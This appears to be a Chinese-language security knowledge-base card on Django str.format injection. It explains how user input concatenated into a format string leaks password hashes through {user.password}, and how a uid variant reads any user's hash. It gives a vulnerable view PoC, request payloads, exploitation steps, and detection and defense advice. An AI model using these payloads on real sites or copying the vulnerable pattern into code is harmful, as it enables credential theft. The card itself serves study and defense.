---
id: web-python-ssti-django-str-format-user-password-hash-leak
title: Django str.format 注入直读用户密码哈希：{user.password} 泄露当前用户，get_object_or_404(User, pk=uid) 视图可读任意用户
type: scenario
domain: web
path: web/python/ssti
technique: django-format-injection-user-password-hash-leak
tags:
- python
- django
- format-string
- str-format
- injection
- password-hash
- information-disclosure
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1534
  verified_at: '2026-12-22T14:45:00+08:00'
  notes: 已对照原文全文与截图 01/02/03 核对：{user.password} 回显密码哈希、get_object_or_404(User, pk=uid) 视图读任意用户（uid=2 示例）与原文一致；哈希已用占位符脱敏。dedup 排除自身后无既有卡同链（与同篇 SECRET_KEY 链卡载荷/泄露资产不同，与既有 globals 链/匿名用户链/模板 SSTI 卡均不同）。未实跑。
url: /docs/web/python/ssti/web-python-ssti-django-str-format-user-password-hash-leak/
draft: false
kb_aliases:
- Django 格式化字符串注入
- str.format 注入 {user.password}
- '{user.password} 密码哈希'
- Django 密码哈希泄露
- request.GET 拼入 format
---

## 一句话结论

Django 视图把 `request.GET` 参数直接拼进随后 `.format(user=request.user)` 的格式串时，用户输入里的 `{user.password}` 会被 Python `str.format` 当作字段表达式求值并直接回显当前用户的密码哈希（`pbkdf2_sha256$...`）；若视图用 `get_object_or_404(User, pk=request.GET.get('uid'))` 把指定用户对象传给 format，则用 `{user.pk}|{user.username}|{user.password}` 可读出任意用户的密码哈希。

## 原理

- Python `str.format` 的字段名支持属性访问（`{user.password}`）与下标访问（`{arr[2]}`），可任意深度嵌套（`{user.groups...}`）；而 `%` 格式化只能按位置/名字取顶层参数。
- 若格式串由 `'Hello {user}, This is your email: ' + request.GET.get('email')` 拼成，攻击者输入中的 `{...}` 就成为格式串的一部分；`.format(user=request.user)` 求值时会对 `user` 对象做属性遍历并替换为对应值，等于把「任意对象属性链求值」交给攻击者。
- `request.user` 是当前登录用户对象，其 `password` 属性即 Django 存储的密码哈希（原文示例形如 `pbkdf2_sha256$30000$<salt>$<hash>=`）。
- 任意用户变体：视图 `user = get_object_or_404(User, pk=request.GET.get('uid'))` 后 `template.format(user=user)`，请求 `?uid=2&email={user.pk}|{user.username}|{user.password}` 即输出 uid=2 用户的主键、用户名和密码哈希（原文示例读出 `2 | test | pbkdf2_sha256$...`）。
- 危害：密码哈希可离线字典/爆破（弱口令很快出明文），也可用于撞库或进一步攻击；泄露本身不需要登录（uid 变体）或只需普通账号（request.user 变体）。

## 触发条件

- Django 视图把用户可控输入拼进随后调用 `.format(...)` 的字符串（如 `'...' + request.GET.get(...)` 再 `.format(user=...)`）。
- 传入 format 的对象带有敏感属性（如 Django User 的 `password` 哈希）。
- 响应回显 format 结果。

## 利用步骤

1. 正常访问视图，确认回显格式（如 `Hello admin, This is your email: ...`）。
2. 提交 `?email={user.password}`，响应中出现当前用户的密码哈希。
3. 若视图按 uid 取用户（`get_object_or_404(User, pk=uid)`），提交 `?uid=<id>&email={user.pk}|{user.username}|{user.password}` 读任意用户（原文示例 uid=2 读出 test 的主键/用户名/密码哈希）。
4. 也可用 `{user.username}`、`{user.email}`、`{user.is_superuser}` 等属性枚举信息；进一步可走属性链读其它对象（见关联卡）。

## PoC

```python
# 视图（原文）
def view(request, *args, **kwargs):
    template = 'Hello {user}, This is your email: ' + request.GET.get('email')
    return HttpResponse(template.format(user=request.user))
```

```text
# 请求 / 响应（原文）
GET /?email={user.password}
→ Hello admin, This is your email: pbkdf2_sha256$30000$<salt>$<hash>=

# 任意用户变体（原文）
def view(request, *args, **kwargs):
    user = get_object_or_404(User, pk=request.GET.get('uid'))
    template = 'This is {user}\'s email: ' + request.GET.get('email')
    return HttpResponse(template.format(user=user))

GET /?uid=2&email={user.pk}|{user.username}|{user.password}
→ This is test's email: 2 | test | pbkdf2_sha256$30000$<salt>$<hash>=
```

说明：原文在本地 Django 环境实测回显，未在本机复现。

## 变体与关联

- 同注入读 SECRET_KEY：[[web-python-deserialization-django-format-injection-secret-key-pickle-session-rce]]（`__class__.__init__.__globals__[settings]` 链 → SECRET_KEY → signed_cookies PickleSerializer session RCE）、[[web-python-ssti-django-str-format-anonymoususer-groups-manager-queryset-settings-secret-key]]（匿名用户 `_groups`→Manager→QuerySet→settings 链）。
- 本卡另一属性链（模型元数据 → admin 应用 settings）：[[web-python-ssti-django-str-format-model-meta-app-config-admin-settings-secret-key]]。
- 其它 format 注入：[[web-python-ssti-str-format-double-format-dict-leak-flask-secret]]、[[web-python-ssti-flask-double-format-sqlalchemy-model-globals-secret-key]]。
- 变体：`{user.email}`、`{user.username}` 等信息泄露；`{user.__class__...}` 链可继续深入；`get_object_or_404` 视图可枚举任意 uid。

## 检测与防御

- 检测：请求参数中出现 `{user.`、`{`、`}`、`password`、`__` 等字段表达式；响应中出现 `pbkdf2_sha256$` 等密码哈希串。
- 防御：不要把用户输入拼进 format 格式串（固定模板 + 数据分离；或对 `{`/`}` 转义为 `{{`/`}}`）；用 Django 模板渲染而非 `str.format`；最小化传入 format 的对象；哈希泄露后强制重置弱口令用户。
